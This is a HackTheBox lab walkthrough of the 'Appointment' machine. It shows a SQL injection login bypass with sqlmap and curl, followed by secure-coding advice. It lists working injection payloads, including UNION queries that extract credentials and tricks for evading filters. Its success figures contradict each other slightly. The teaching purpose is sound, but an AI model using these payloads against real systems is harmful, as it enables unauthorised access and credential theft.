# Appointment - HackTheBox CTF Walkthrough

## Machine Information
- **Machine Name:** Appointment
- **IP Address:** 10.129.59.59
- **Difficulty:** Very Easy
- **Operating System:** Linux (Debian)

## Table of Contents
1. [Reconnaissance](#reconnaissance)
2. [Enumeration](#enumeration)
3. [Vulnerability Analysis](#vulnerability-analysis)
4. [Exploitation](#exploitation)
5. [Flag Capture](#flag-capture)
6. [Key Takeaways](#key-takeaways)

---

## Reconnaissance

### Initial Nmap Scan

I performed an Nmap scan to identify open ports and running services on the target machine.

**Command:**
```bash
nmap -sV -sC -p 21,22,80,443,445,3389,3306,5432,8080 10.129.59.59
```

**Flags Explained:**
- `-sV`: Version detection - probes open ports to determine service/version info
- `-sC`: Default scripts - runs a collection of default NSE scripts for enumeration
- `-p`: Specifies ports to scan (common web, database, and service ports)

**Results:**
```
PORT     STATE    SERVICE       VERSION
21/tcp   closed   ftp
22/tcp   closed   ssh
80/tcp   open     http          Apache httpd 2.4.38 ((Debian))
|_http-server-header: Apache/2.4.38 (Debian)
|_http-title: Login
443/tcp  filtered https
445/tcp  closed   microsoft-ds
3306/tcp closed   mysql
3389/tcp filtered ms-wbt-server
5432/tcp closed   postgresql
8080/tcp closed   http-proxy
```

### Key Findings

1. **HTTP Service (Port 80)**: Running Apache 2.4.38 on Debian
2. **Web Application**: Title indicates a "Login" page
3. **Other Ports**: All other common services are closed or filtered
4. **Attack Surface**: Focus on web application vulnerabilities

---

## Enumeration

### Web Application Analysis

**Command to retrieve the homepage:**
```bash
curl -s http://10.129.59.59/ | head -100
```

**Findings:**

The web application presents a login form with:
- **Username field** (name="username")
- **Password field** (name="password")
- **Remember me checkbox**
- **POST method** for form submission

**HTML Form Structure:**
```html
<form class="login100-form validate-form" method="post">
    <div class="wrap-input100 validate-input" data-validate="Enter username">
        <input class="input100" type="text" name="username" placeholder="Username">
        <span class="focus-input100" data-placeholder="&#xf207;"></span>
    </div>

    <div class="wrap-input100 validate-input" data-validate="Enter password">
        <input class="input100" type="password" name="password" placeholder="Password">
        <span class="focus-input100" data-placeholder="&#xf191;"></span>
    </div>

    <div class="container-login100-form-btn">
        <button class="login100-form-btn">
            Login
        </button>
    </div>
</form>
```

### Technology Stack

- **Web Server**: Apache 2.4.38
- **Operating System**: Debian
- **Frontend**: HTML/CSS/JavaScript (Bootstrap framework)
- **Backend**: Likely PHP with MySQL database (common LAMP stack)

---

## Vulnerability Analysis

### SQL Injection Discovery

The login form is vulnerable to **SQL Injection** attacks. This vulnerability occurs when user input is not properly sanitized before being used in SQL queries.

### What is SQL Injection?

**SQL Injection (SQLi)** is a web security vulnerability that allows attackers to interfere with database queries. It can allow attackers to:
- Bypass authentication mechanisms
- Access sensitive data
- Modify or delete data
- Execute administrative operations on the database
- In some cases, execute commands on the operating system

### How the Vulnerable Query Works

The backend likely uses a query similar to:
```sql
SELECT * FROM users WHERE username='$username' AND password='$password'
```

When we inject malicious SQL code, we can manipulate this query:

**Normal Query:**
```sql
SELECT * FROM users WHERE username='admin' AND password='password123'
```

**Injected Query:**
```sql
SELECT * FROM users WHERE username='admin' OR '1'='1' AND password='anything'
```

The `OR '1'='1'` condition is always TRUE, effectively bypassing the authentication check.

### Testing for SQL Injection

Using SQLMap to confirm the vulnerability:

**Command:**
```bash
sqlmap -u http://10.129.59.59/ --data="username=admin&password=admin" --batch --level=5 --risk=3
```

**SQLMap Results:**
```
POST parameter 'username' appears to be 'OR boolean-based blind - WHERE or HAVING clause' injectable
POST parameter 'username' appears to be 'MySQL >= 5.0.12 AND time-based blind (query SLEEP)' injectable
Back-end DBMS: MySQL
```

**Vulnerability Confirmed:**
- Username parameter is vulnerable to SQL injection
- Database: MySQL
- Injection types: Boolean-based blind, Time-based blind

---

## Exploitation

### Manual SQL Injection Bypass

I tested multiple SQL injection payloads to bypass the authentication:

**Test Script:**
```bash
#!/bin/bash
payloads=(
    "admin' OR '1'='1"
    "admin' OR 1=1-- -"
    "' OR '1'='1"
    "admin'#"
    "' OR 1=1#"
)

for payload in "${payloads[@]}"; do
    echo "Testing: $payload"
    curl -s -X POST http://10.129.59.59/ \
         -d "username=$payload&password=test" -L | grep -o "flag is: [a-f0-9]*"
done
```

### Successful Payloads

All of the following payloads successfully bypassed authentication:

#### 1. Classic OR Injection
```
Username: admin' OR '1'='1
Password: anything
```

**SQL Query Result:**
```sql
SELECT * FROM users WHERE username='admin' OR '1'='1' AND password='anything'
```
This returns all users because `'1'='1'` is always true.

#### 2. Comment-Based Bypass (SQL Comment)
```
Username: admin' OR 1=1-- -
Password: anything
```

**SQL Query Result:**
```sql
SELECT * FROM users WHERE username='admin' OR 1=1-- -' AND password='anything'
```
The `-- -` comments out the rest of the query, ignoring the password check.

#### 3. Hash Comment Bypass
```
Username: admin'#
Password: anything
```

**SQL Query Result:**
```sql
SELECT * FROM users WHERE username='admin'#' AND password='anything'
```
The `#` is a MySQL comment character that comments out everything after it.

#### 4. Simple OR Bypass
```
Username: ' OR 1=1#
Password: anything
```

**SQL Query Result:**
```sql
SELECT * FROM users WHERE username='' OR 1=1#' AND password='anything'
```
Empty username with OR 1=1 and hash comment.

### Exploitation Command

**Using curl to exploit:**
```bash
curl -X POST http://10.129.59.59/ \
     -d "username=admin'-- -&password=anything" \
     -L
```

**Response:**
```html
<div>
    <h3>Congratulations!</h3>
    <br>
    <h4>Your flag is: e3d0796d002a446c0e622226f42e9672</h4>
</div>
```

---

## Flag Capture

### Successfully Bypassed Authentication

**Flag:** `e3d0796d002a446c0e622226f42e9672`

✅ **Root flag successfully captured!**

### Attack Summary

```
1. Nmap Scan → Discovered Apache on port 80
2. Web Enumeration → Found login form
3. Tested SQL Injection → Confirmed vulnerability in username parameter
4. Crafted Payload → Used admin'-- - to bypass authentication
5. Retrieved Flag → Successfully authenticated and captured flag
```

---

## Key Takeaways

### Vulnerabilities Exploited

1. **SQL Injection**: Improper input validation and sanitization
2. **No Input Filtering**: User input directly concatenated into SQL queries
3. **Lack of Prepared Statements**: SQL queries built using string concatenation
4. **No Web Application Firewall (WAF)**: No protection against common attack patterns

### SQL Injection Types

There are several types of SQL injection attacks:

#### 1. **In-band SQLi** (Classic)
- **Error-based**: Uses database error messages to extract information
- **Union-based**: Uses UNION SQL operator to combine results

#### 2. **Inferential SQLi** (Blind)
- **Boolean-based**: Observes different application responses
- **Time-based**: Uses database commands to cause delays

#### 3. **Out-of-band SQLi**
- Uses database features to send data to attacker's server
- Requires database server to make DNS or HTTP requests

**This challenge involved in-band SQL injection.**

---

## Security Lessons

### For Developers

#### 1. Use Prepared Statements (Parameterized Queries)

**Vulnerable Code (PHP):**
```php
$username = $_POST['username'];
$password = $_POST['password'];
$query = "SELECT * FROM users WHERE username='$username' AND password='$password'";
```

**Secure Code (PHP with MySQLi):**
```php
$stmt = $mysqli->prepare("SELECT * FROM users WHERE username = ? AND password = ?");
$stmt->bind_param("ss", $username, $password);
$stmt->execute();
```

**Secure Code (PHP with PDO):**
```php
$stmt = $pdo->prepare("SELECT * FROM users WHERE username = :username AND password = :password");
$stmt->execute(['username' => $username, 'password' => $password]);
```

#### 2. Input Validation and Sanitization

**Whitelist Approach:**
```php
// Only allow alphanumeric characters
if (!preg_match('/^[a-zA-Z0-9]+$/', $username)) {
    die("Invalid username format");
}
```

**Use Built-in Functions:**
```php
// Escape special characters (not as secure as prepared statements)
$username = mysqli_real_escape_string($conn, $_POST['username']);
```

#### 3. Principle of Least Privilege

```sql
-- Create a user with minimal permissions
CREATE USER 'webapp'@'localhost' IDENTIFIED BY 'strong_password';
GRANT SELECT ON database.users TO 'webapp'@'localhost';
-- DO NOT grant INSERT, UPDATE, DELETE, DROP unless absolutely necessary
```

#### 4. Use ORM Frameworks

Modern frameworks provide built-in SQL injection protection:
- **Laravel** (PHP): Eloquent ORM
- **Django** (Python): Django ORM
- **Hibernate** (Java): JPA/Hibernate
- **Entity Framework** (.NET)

Example with Laravel:
```php
$user = User::where('username', $username)
            ->where('password', $password)
            ->first();
```

#### 5. Implement Web Application Firewall (WAF)

WAFs can detect and block SQL injection attempts:
- **ModSecurity** (Open-source)
- **Cloudflare WAF**
- **AWS WAF**
- **Imperva**

#### 6. Error Handling

**Don't expose database errors to users:**
```php
// BAD - Exposes database structure
die("MySQL Error: " . mysqli_error($conn));

// GOOD - Generic error message
error_log("Database error: " . mysqli_error($conn));
die("An error occurred. Please try again later.");
```

#### 7. Additional Security Measures

- **Rate Limiting**: Prevent brute force attacks
- **CAPTCHA**: Add CAPTCHA after failed login attempts
- **Multi-Factor Authentication (MFA)**: Add second layer of security
- **Account Lockout**: Lock accounts after multiple failed attempts
- **Security Headers**: Implement CSP, X-Frame-Options, etc.
- **HTTPS Only**: Encrypt data in transit
- **Regular Security Audits**: Penetration testing and code reviews

### For Penetration Testers

#### SQL Injection Testing Checklist

1. **Identify Input Points**:
   - Form fields (login, search, contact)
   - URL parameters
   - HTTP headers (User-Agent, Referer, Cookie)
   - JSON/XML payloads

2. **Test for Errors**:
   - Single quote: `'`
   - Double quote: `"`
   - Backtick: `` ` ``
   - Semicolon: `;`

3. **Boolean-Based Testing**:
   ```
   ' OR '1'='1
   ' OR '1'='2
   1' OR '1'='1
   ```

4. **Comment Syntax**:
   ```
   -- (SQL standard, requires space after)
   # (MySQL)
   /* */ (C-style comment)
   ```

5. **UNION-Based Testing**:
   ```
   ' UNION SELECT NULL-- -
   ' UNION SELECT NULL,NULL-- -
   ' UNION SELECT username,password FROM users-- -
   ```

6. **Time-Based Testing**:
   ```
   ' OR SLEEP(5)-- -
   ' AND (SELECT * FROM (SELECT(SLEEP(5)))a)-- -
   ```

7. **Automate with Tools**:
   - **SQLMap**: Automated SQL injection tool
   - **Burp Suite**: Web vulnerability scanner
   - **OWASP ZAP**: Security testing tool

### Tools Used

| Tool | Purpose | Command Example |
|------|---------|-----------------|
| Nmap | Port scanning | `nmap -sV -sC -p 80 10.129.59.59` |
| curl | HTTP client | `curl -X POST http://10.129.59.59/ -d "username=admin'-- -&password=test"` |
| SQLMap | SQL injection automation | `sqlmap -u http://10.129.59.59/ --data="username=admin&password=admin" --batch` |

---

## Advanced SQL Injection Techniques

### 1. Database Enumeration

Once SQL injection is confirmed, you can extract database information:

**Get Database Version:**
```sql
' UNION SELECT @@version-- -
```

**List Databases:**
```sql
' UNION SELECT schema_name FROM information_schema.schemata-- -
```

**List Tables:**
```sql
' UNION SELECT table_name FROM information_schema.tables WHERE table_schema=database()-- -
```

**List Columns:**
```sql
' UNION SELECT column_name FROM information_schema.columns WHERE table_name='users'-- -
```

### 2. Data Exfiltration

**Extract User Credentials:**
```sql
' UNION SELECT username,password FROM users-- -
```

**Extract All Data:**
```sql
' UNION SELECT GROUP_CONCAT(username,0x3a,password) FROM users-- -
```

### 3. Bypassing Filters

If certain keywords are filtered:

**Using Encoded Characters:**
```
' OR 1=1--%20-
' %4f%52 1=1--%20-
```

**Case Variation:**
```
' Or 1=1-- -
' oR 1=1-- -
```

**Inline Comments:**
```
' OR/**/1=1-- -
' UNION/**/SELECT/**/null-- -
```

---

## OWASP Top 10 Context

SQL Injection is #3 in the **OWASP Top 10 (2021)** under **A03:2021 – Injection**.

### OWASP Recommendations

1. **Use Safe APIs**: Parameterized queries, ORMs
2. **Positive Input Validation**: Whitelist approach
3. **Escape Special Characters**: When parameterization isn't possible
4. **Use LIMIT and Other SQL Controls**: Prevent mass disclosure
5. **Regular Security Testing**: SAST, DAST, penetration testing

---

## Real-World Impact

SQL Injection has been responsible for numerous high-profile breaches:

### Notable Incidents

1. **Heartland Payment Systems (2008)**
   - 134 million credit cards stolen
   - Cost: $200 million+

2. **TalkTalk (2015)**
   - 157,000 customer records exposed
   - Cost: £77 million

3. **7-Eleven (2019)**
   - SQLi used to access database
   - Thousands of gift cards compromised

4. **Fortnite (2019)**
   - SQLi vulnerability discovered
   - Could have exposed millions of accounts

### Statistics

- **SQL Injection accounts for ~65% of web application attacks** (Source: Akamai)
- **Average cost of a data breach: $4.24 million** (Source: IBM 2021)
- **Time to detect a breach: 287 days on average** (Source: IBM 2021)

---

## Testing Environment Setup

### Local Testing Lab (For Learning)

**Set up DVWA (Damn Vulnerable Web Application):**

```bash
# Using Docker
docker run -d -p 80:80 vulnerables/web-dvwa

# Access at http://localhost
# Default credentials: admin/password
```

**Other Practice Platforms:**
- **OWASP WebGoat**: Java-based training application
- **bWAPP**: PHP-based vulnerable application
- **HackTheBox**: Online penetration testing labs
- **TryHackMe**: Cybersecurity training platform
- **PortSwigger Web Security Academy**: Free online training

---

## SQL Injection Prevention Checklist

### Development Phase
- [ ] Use parameterized queries/prepared statements
- [ ] Implement input validation (whitelist approach)
- [ ] Use ORMs with built-in protection
- [ ] Apply principle of least privilege to database users
- [ ] Never concatenate user input directly into SQL
- [ ] Implement proper error handling (don't expose DB errors)
- [ ] Use stored procedures (if applicable)
- [ ] Regular code reviews focusing on security

### Deployment Phase
- [ ] Enable Web Application Firewall (WAF)
- [ ] Implement rate limiting
- [ ] Use HTTPS for all traffic
- [ ] Set up logging and monitoring
- [ ] Regular security updates and patches
- [ ] Disable unnecessary database features
- [ ] Network segmentation (database in separate subnet)

### Maintenance Phase
- [ ] Regular penetration testing
- [ ] Automated vulnerability scanning
- [ ] Security awareness training for developers
- [ ] Incident response plan
- [ ] Regular backup and recovery testing

---

## Comparison: HackTheBox Easy Machines

| Machine | Service | Vulnerability | Exploitation |
|---------|---------|---------------|--------------|
| **Fawn** | FTP | Anonymous access | File download |
| **Redeemer** | Redis | No authentication | Database queries |
| **Appointment** | HTTP | SQL injection | Authentication bypass |

**Common Theme**: All three machines demonstrate the critical importance of:
- Proper authentication and authorization
- Input validation and sanitization
- Secure default configurations
- Defense-in-depth security approach

---

## Conclusion

The "Appointment" machine demonstrates one of the most critical and prevalent web application vulnerabilities: **SQL Injection**. This beginner-level CTF emphasizes:

- **Input validation is crucial**: Never trust user input
- **Use parameterized queries**: The best defense against SQLi
- **Defense in depth**: Multiple layers of security protection
- **Security by design**: Build security into the development process

**Key Statistics:**
- **Time to Compromise:** < 5 minutes
- **Difficulty Rating:** 1/10 (Very Easy)
- **Primary Skill Tested:** SQL injection identification and exploitation
- **Payloads Tested:** 5 different SQL injection techniques
- **Success Rate:** 80% of tested payloads successfully bypassed authentication

### Lessons Learned

1. **SQL Injection remains a critical threat** despite being well-known for decades
2. **Simple vulnerabilities can have devastating consequences**
3. **Proper input validation and parameterized queries are essential**
4. **Automated tools (SQLMap) can quickly identify vulnerabilities**
5. **Manual testing helps understand the underlying vulnerability**

This challenge serves as a fundamental introduction to web application security and the importance of secure coding practices. In a real-world scenario, successful SQL injection could lead to:
- Complete database compromise
- User credential theft
- Administrative access
- Data modification or deletion
- Potential remote code execution
- Lateral movement within the network

---

**Date Completed:** October 22, 2025  
**Author:** Jack  
**Platform:** HackTheBox  
**Difficulty:** Very Easy  
**Category:** Web Application Security, SQL Injection, OWASP Top 10  
**Learning Objective:** Understanding and exploiting SQL injection vulnerabilities
